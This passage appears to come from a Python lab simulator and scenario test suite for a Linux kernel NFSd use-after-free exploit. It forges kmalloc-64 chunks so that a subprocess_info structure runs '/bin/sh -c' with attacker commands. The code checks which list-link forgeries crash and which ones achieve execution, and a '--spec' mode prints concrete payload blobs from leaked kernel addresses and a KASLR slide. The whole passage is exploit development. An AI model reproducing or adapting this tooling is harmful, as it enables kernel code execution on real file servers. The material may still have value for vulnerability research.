            % (lab.m.q(A + C_NX), lab.m.q(A + C_PR), X + XP_USERS))
    if forge == "prev":
        b[0x20:0x28] = bytes(8)          # 0 = "prev is NULL" / stale backlink
        lab.out("[case] FORGED u.list.prev = %#x"
                % int.from_bytes(b[0x20:0x28], "little"))
    elif forge == "next":
        b[0x18:0x20] = (X + XP_USERS + 0x40).to_bytes(8, "little")
        lab.out("[case] FORGED u.list.next = %#x" % (X + XP_USERS + 0x40))
    ex = Exploit(lab, page, X, verbose=False)
    ex.phase(S, layout_S(T, lab.SH), 4, 0x38, 8)
    ex.phase(T, layout_T(T, lab.SH, b"id>/tmp/p"), 4, 0x38, 8)
    ex.phase(A, bytes(b), 4, 0x34, 4)
    try:
        ex.trigger()
        lab.run_threads()
    except (Bug, Fault) as e:
        suite.check(forge != "none", "%s + forged %s -> fatal %s: %s"
                    % (tag, forge, type(e).__name__, e))
        return lab
    suite.check(forge == "none" and len(lab.execs) == 1,
                "%s + real links -> exec, no BUG" % tag)
    return lab


def sc_prev_newest(suite, quiet):
    _prev_case(suite, 2, "none", "A NEWEST")


def sc_prev_newest_forged(suite, quiet):
    _prev_case(suite, 2, "prev", "A NEWEST")


def sc_prev_middle(suite, quiet):
    _prev_case(suite, 1, "none", "A MIDDLE")


def sc_prev_middle_forged(suite, quiet):
    _prev_case(suite, 1, "prev", "A MIDDLE")


def sc_prev_oldest(suite, quiet):
    _prev_case(suite, 0, "none", "A OLDEST")


def sc_prev_oldest_forged_prev(suite, quiet):
    _prev_case(suite, 0, "prev", "A OLDEST")


def sc_prev_oldest_forged_next(suite, quiet):
    _prev_case(suite, 0, "next", "A OLDEST")


def sc_S_onlist(suite, quiet):
    """S = A+0x40 is a conn of X: the spill chunk is itself walked."""
    lab, page, X, W, xc, wc = build_world("XX")   # 2 conns of X, adjacent
    A, cS = xc[0], xc[1]                          # A older, S = A+0x40 newer
    assert cS == A + CN
    lab.out("[case] S=%#x is a conn of X, registered before A" % cS)
    b = bytearray(layout_A(lab.m.q(A + C_PERS), lab.m.q(A + C_PERS + 8), X,
                           lab.m.q(A + C_NX), lab.m.q(A + C_PR), lab.CUMH))
    ex = Exploit(lab, page, X, verbose=False)
    ex.phase(cS, layout_S(cS + 2 * CN, lab.SH), 4, 0x38, 8)
    ex.phase(A, bytes(b), 4, 0x34, 4)
    try:
        ex.trigger()
        lab.run_threads()
    except (Bug, Fault) as e:
        suite.check(True, "S on X's list -> fatal %s: %s" % (type(e).__name__, e))
        return lab
    raise AssertionError("S on X's list must be fatal")


def sc_T_onlist(suite, quiet):
    """T = A+0x80 is a conn of X."""
    lab, page, X, W, xc, wc = build_world("XXX")
    A, cS, cT = xc[0], xc[1], xc[2]
    assert (cS, cT) == (A + CN, A + 2 * CN)
    lab.out("[case] T=%#x is a conn of X, registered first" % cT)
    b = bytearray(layout_A(lab.m.q(A + C_PERS), lab.m.q(A + C_PERS + 8), X,
                           lab.m.q(A + C_NX), lab.m.q(A + C_PR), lab.CUMH))
    ex = Exploit(lab, page, X, verbose=False)
    ex.phase(cS, layout_S(cT, lab.SH), 4, 0x38, 8)
    ex.phase(cT, layout_T(cT, lab.SH, b"id>/tmp/p"), 4, 0x38, 8)
    ex.phase(A, bytes(b), 4, 0x34, 4)
    try:
        ex.trigger()
        lab.run_threads()
    except (Bug, Fault) as e:
        suite.check(True, "T on X's list -> fatal %s: %s" % (type(e).__name__, e))
        return lab
    raise AssertionError("T on X's list must be fatal")


def sc_persession_forged(suite, quiet):
    """A's cn_persession forged while a sibling conn of the same session dies."""
    lab, page, X, W, xc, wc = build_world("XWW", sessions_per_xprt=1)
    # rebuild X so that two of its conns share ONE session
    lab2, page2, X2, W2, xc2, wc2 = build_world("XWWXWW",
                                                page_base=PAGE64 + 0x4000,
                                                sessions_per_xprt=2)
    A = xc2[1]
    lab2.out("[case] A=%#x shares its session with %#x" % (A, xc2[0]))
    b = bytearray(layout_A(lab2.m.q(A + C_PERS), lab2.m.q(A + C_PERS + 8), X2,
                           lab2.m.q(A + C_NX), lab2.m.q(A + C_PR), lab2.CUMH))
    b[0x00:0x10] = bytes(16)                     # cn_persession = {0,0}
    ex = Exploit(lab2, page2, X2, verbose=False)
    ex.phase(A + CN, layout_S(A + 2 * CN, lab2.SH), 4, 0x38, 8)
    ex.phase(A, bytes(b), 4, 0x34, 4)
    try:
        ex.trigger()
        lab2.run_threads()
    except (Bug, Fault) as e:
        suite.check(True, "forged cn_persession + sibling conn_lost -> fatal %s: %s"
                    % (type(e).__name__, e))
        return lab2
    raise AssertionError("forged cn_persession must be fatal when a sibling "
                         "se_conns entry is deleted")


def sc_multi(suite, quiet):
    """General D1: X carries 3 conns; the whole chain is in the window."""
    lab, page, X, W, xc, wc = build_world("XWWXWWXWW")
    blob = blob_of(lab, page)
    triple, why = find_triple(blob, page.base)
    suite.check(bool(triple) and triple[0] == xc[2],
                "find_triple picks the NEWEST conn of a 3-conn X (A=%s, %s)"
                % (hex(triple[0]) if triple else None, why))
    A, S, T, info = triple
    suite.check(info["n"] == 3 and info["pos"] == 0,
                "chain of %d conns, A at position %d (newest first)"
                % (info["n"], info["pos"]))
    bA = layout_A(info["cA"]["pers"], info["cA"]["persp"], info["cA"]["xp"],
                  info["cA"]["nx"], info["cA"]["pr"], lab.CUMH)
    ex = Exploit(lab, page, X, verbose=False)
    ex.phase(S, layout_S(T, lab.SH), 4, 0x38, 8)
    ex.phase(T, layout_T(T, lab.SH, b"id>/tmp/p"), 4, 0x38, 8)
    ex.phase(A, bA, 4, 0x34, 4)
    ex.trigger()
    lab.run_threads()
    suite.check(len(lab.execs) == 1,
                "3-conn X: newer conns are lost cleanly, A execs")


def sc_pick_next(suite, quiet):
    """A's +0x40 is a conn of X -> reject, fall through to the next A."""
    lab, page, X, W, xc, wc = build_world("XWWXWX")
    blob = blob_of(lab, page)
    lab.out("[case] X conns (chunk order) = %s" % ["%#x" % c for c in xc])
    triple, why = find_triple(blob, page.base)
    suite.check(bool(triple) and triple[0] == xc[0],
                "find_triple skips the two conns whose A+0x40 is on X's list "
                "and returns A=%s (%s)" % (hex(triple[0]) if triple else None, why))
    lab.out("[case] rejection log: %s" % why)
    if not triple:
        return
    A, S, T, info = triple
    bA = layout_A(info["cA"]["pers"], info["cA"]["persp"], info["cA"]["xp"],
                  info["cA"]["nx"], info["cA"]["pr"], lab.CUMH)
    ex = Exploit(lab, page, X, verbose=False)
    ex.phase(S, layout_S(T, lab.SH), 4, 0x38, 8)
    ex.phase(T, layout_T(T, lab.SH, b"id>/tmp/p"), 4, 0x38, 8)
    ex.phase(A, bA, 4, 0x34, 4)
    ex.trigger()
    lab.run_threads()
    suite.check(len(lab.execs) == 1, "the fallback candidate executes")


def sc_bridge_impossible(suite, quiet):
    """A 'bridge' node cannot skip a real neighbour: its prev would be stale."""
    lab, page, X, W, xc, wc = build_world("XWWXWW")
    A = xc[1]                                    # newest
    real_next = lab.m.q(A + C_NX)
    S, T = A + CN, A + 2 * CN
    lab.out("[case] try to splice a forged list node at T=%#x so that the walk "
            "skips the real successor %#x" % (T, real_next - C_NX))
    bA = bytearray(layout_A(lab.m.q(A + C_PERS), lab.m.q(A + C_PERS + 8), X,
                            lab.m.q(A + C_NX), lab.m.q(A + C_PR), lab.CUMH))
    bA[0x18:0x20] = (T + C_NX).to_bytes(8, "little")     # A.next -> bridge
    bT = bytearray(CN)
    bT[0x00:0x08] = real_next.to_bytes(8, "little")      # bridge.next
    bT[0x08:0x10] = (A + C_NX).to_bytes(8, "little")     # bridge.prev
    bT[0x10:0x18] = lab.RETFN.to_bytes(8, "little")
    ex = Exploit(lab, page, X, verbose=False)
    ex.phase(S, layout_S(T, lab.SH), 4, 0x38, 8)
    ex.phase(T, bytes(bT), 4, 0x10, 8)
    ex.phase(A, bytes(bA), 4, 0x34, 4)
    try:
        ex.trigger()
        lab.run_threads()
    except (Bug, Fault) as e:
        suite.check(True, "bridge splice -> fatal %s: %s" % (type(e).__name__, e))
        return lab
    suite.check(False, "bridge splice must not work")


def sc_not_conn(suite, quiet):
    """A+0x40 is a plain (non-conn) chunk: the filter must reject it."""
    lab, page, X, W, xc, wc = build_world("X..", )     # '.' = plain kmalloc-64
    blob = blob_of(lab, page)
    triple, why = find_triple(blob, page.base)
    suite.check(triple is None and "not conn-shaped" in why,
                "plain neighbour at A+0x40 -> reject (%s)" % why)


def sc_freed_conn(suite, quiet):
    """A+0x40 is a conn that nfsd4_conn_lost already freed (POISON1)."""
    lab, page, X, W, xc, wc = build_world("XWW")
    A = xc[0]
    S = A + CN
    lab.m.wq(S + C_PERS, POISON1)                # killed by conn_lost
    lab.m.wq(S + C_PR, POISON2)
    blob = blob_of(lab, page)
    triple, why = find_triple(blob, page.base)
    lab.out("[case] S=%#x carries POISON1 in cn_persession (already free)" % S)
    suite.check(triple is None and "already freed" in why,
                "freed conn at A+0x40 -> reject (%s)" % why)


def sc_sibling_ok(suite, quiet):
    """2 conns of X in ONE session: the sibling's conn_lost needs A's real
    cn_persession (and it must pass), while A's callback is ours."""
    lab, page, X, W, xc, wc = build_world("XWWXWW", sessions_per_xprt=2,
                                          page_base=PAGE64 + 0x4000)
    A = xc[0]                                    # older of the two
    S, T = A + CN, A + 2 * CN
    lab.out("[case] A=%#x and %#x share session %#x (se_conns=%#x)"
            % (A, xc[1], lab.m.q(A + C_SES), lab.m.q(A + C_SES) + SE_CONNS))
    bA = layout_A(lab.m.q(A + C_PERS), lab.m.q(A + C_PERS + 8), X,
                  lab.m.q(A + C_NX), lab.m.q(A + C_PR), lab.CUMH)
    ex = Exploit(lab, page, X, verbose=False)
    ex.phase(S, layout_S(T, lab.SH), 4, 0x38, 8)
    ex.phase(T, layout_T(T, lab.SH, b"id>/tmp/p"), 4, 0x38, 8)
    ex.phase(A, bA, 4, 0x34, 4)
    ex.trigger()
    lab.run_threads()
    suite.check(len(lab.execs) == 1,
                "sibling conn_lost unlinks from se_conns and frees, A execs")


def sc_order(suite, quiet):
    """LIFO: kfree+kmalloc inside one RPC vs a single mixed bulk spray."""
    lab, page, X, W, xc, wc = build_world("XWWXWW")
    A = xc[0]
    S, T = A + CN, A + 2 * CN
    # variant 1: three kfrees, then one spray of a single content
    for t in (S, T, A):
        lab.kfree64(page, t)
    got = [lab.kmalloc64(page) for _ in range(3)]
    suite.check(got == [A, T, S],
                "LIFO: alloc order %s == reverse of the free order"
                % (" ".join("%#x" % g for g in got)))
    # variant 2: kfree then N allocs inside one RPC -> first == target
    lab2, page2, X2, W2, xc2, wc2 = build_world("XWWXWW", page_base=PAGE64 + 0x2000)
    ex2 = Exploit(lab2, page2, X2, verbose=False)
    ex2.kfree(xc2[0])
    suite.check(lab2.kmalloc64(page2) == xc2[0],
                "same-RPC kfree+OPEN: the first owner name gets the target")


def sc_sh_offsets(suite, quiet):
    """The blobs must parse back to exactly the intended subprocess_info."""
    lab, page, X, W, xc, wc = build_world("XWW")
    A = xc[0]
    S, T = A + CN, A + 2 * CN
    bA = layout_A(lab.m.q(A + C_PERS), lab.m.q(A + C_PERS + 8), X,
                  X + XP_USERS, X + XP_USERS, lab.CUMH)
    bS = layout_S(T, lab.SH)
    cmd = b"id>/srv/nfs/shared/r"
    bT = layout_T(T, lab.SH, cmd)
    lab.m.put(A, bA)
    lab.m.put(S, bS)
    lab.m.put(T, bT)
    u = A + C_NX
    suite.check(lab.m.q(u + SI_PATH) == lab.SH, "path @ A+0x40 (S+0x00) = /bin/sh")
    suite.check(lab.m.q(u + SI_ARGV) == T, "argv @ A+0x48 (S+0x08) = T")
    suite.check(lab.m.q(u + SI_ENVP) == T + 0x18, "envp @ A+0x50 (S+0x10) = T+0x18")
    suite.check(lab.m.d(u + SI_WAIT) & UMH_WAIT_PROC == 0, "wait @ A+0x58 == 0")
    suite.check(lab.m.q(u + SI_INIT) == 0, "init @ A+0x60 == NULL")
    suite.check(lab.m.q(u + SI_CLEANUP) == 0, "cleanup @ A+0x68 == NULL")
    suite.check(lab.m.q(u + SI_COMPLETE) == 0, "complete @ A+0x38 == NULL")
    suite.check([lab.m.q(T + 8 * i) for i in range(3)] == [lab.SH, T + 0x20, T + 0x23],
                "argv[] = {/bin/sh, \"-c\", cmd}")
    suite.check(lab.m.q(T + 0x18) == 0, "argv[3] == NULL == envp[0]")
    suite.check(lab.m.cstr(T + 0x20) == b"-c", "\"-c\" at T+0x20")
    suite.check(lab.m.cstr(T + 0x23) == cmd, "command at T+0x23 (NUL-terminated)")
    suite.check(lab.m.cstr(T + 0x23 + len(cmd) + 1) == b"", "stamp area is NUL-clean")
    suite.check(lab.m.get(T + 0x38, 8) == bytes(8), "T[0x38..]=0 before stamping")


class Suite:
    def __init__(self):
        self.n = 0
        self.bad = []

    def check(self, cond, what):
        self.n += 1
        if not cond:
            self.bad.append(what)
            print("  FAIL  %s" % what)
        else:
            print("  ok    %s" % what)


def emit_spec(a, x, ses, slide, cmd=b"id>/srv/nfs/shared/r", stamp=0):
    """Print the three blobs for one concrete leak instantiation."""
    cumh = KTEXT + slide + OFF_CUMH
    sh = KTEXT + slide + OFF_SH
    s_, t_ = a + CN, a + 2 * CN
    A = layout_A(ses + SE_CONNS, ses + SE_CONNS, x, x + XP_USERS,
                 x + XP_USERS, cumh, stamp)
    S = layout_S(t_, sh)
    T = layout_T(t_, sh, cmd)
    print("A  @%#x = %s" % (a, A.hex()))
    print("S  @%#x = %s" % (s_, S.hex()))
    print("T  @%#x = %s" % (t_, T.hex()))
    print("   cumh=%#x  sh=%#x  head=%#x  se_conns=%#x"
          % (cumh, sh, x + XP_USERS, ses + SE_CONNS))
    return A, S, T


def main(argv):
    if "--spec" in argv:
        a = int(sys.argv[sys.argv.index("--spec") + 1], 0)
        x = int(sys.argv[sys.argv.index("--xprt") + 1], 0)
        ses = int(sys.argv[sys.argv.index("--session") + 1], 0)
        slide = int(sys.argv[sys.argv.index("--slide") + 1], 0)
        emit_spec(a, x, ses, slide)
        return 0
    quiet = "-q" in argv
    s = Suite()
    scenarios = [
        ("reference D1 (singleton xprt)", sc_reference),
        ("A NEWEST, real links", sc_prev_newest),
        ("A NEWEST, forged prev", sc_prev_newest_forged),
        ("A MIDDLE, real links", sc_prev_middle),
        ("A MIDDLE, forged prev=0", sc_prev_middle_forged),
        ("A OLDEST, real links", sc_prev_oldest),
        ("A OLDEST, forged prev=0", sc_prev_oldest_forged_prev),
        ("A OLDEST, forged next", sc_prev_oldest_forged_next),
        ("S = A+0x40 on X's list", sc_S_onlist),
        ("T = A+0x80 on X's list", sc_T_onlist),
        ("forged cn_persession", sc_persession_forged),
        ("general D1, 3-conn xprt", sc_multi),
        ("reject A, pick the next one", sc_pick_next),
        ("bridge splice is impossible", sc_bridge_impossible),
        ("A+0x40 is a plain chunk", sc_not_conn),
        ("A+0x40 is an already-freed conn", sc_freed_conn),
        ("sibling conn in the same session", sc_sibling_ok),
        ("free/alloc ordering", sc_order),
        ("blob parses as subprocess_info", sc_sh_offsets),
    ]
    old = sys.stdout
    for name, fn in scenarios:
        print("\n######## %s" % name)
        t = (lambda s_: None) if quiet else None
        if quiet:
            import io
            sys.stdout = io.StringIO()
        try:
            fn(s, quiet)
        finally:
            sys.stdout = old
    print("\n%d checks, %d failures" % (s.n, len(s.bad)))
    for b in s.bad:
        print("  FAILED: %s" % b)
    return 1 if s.bad else 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
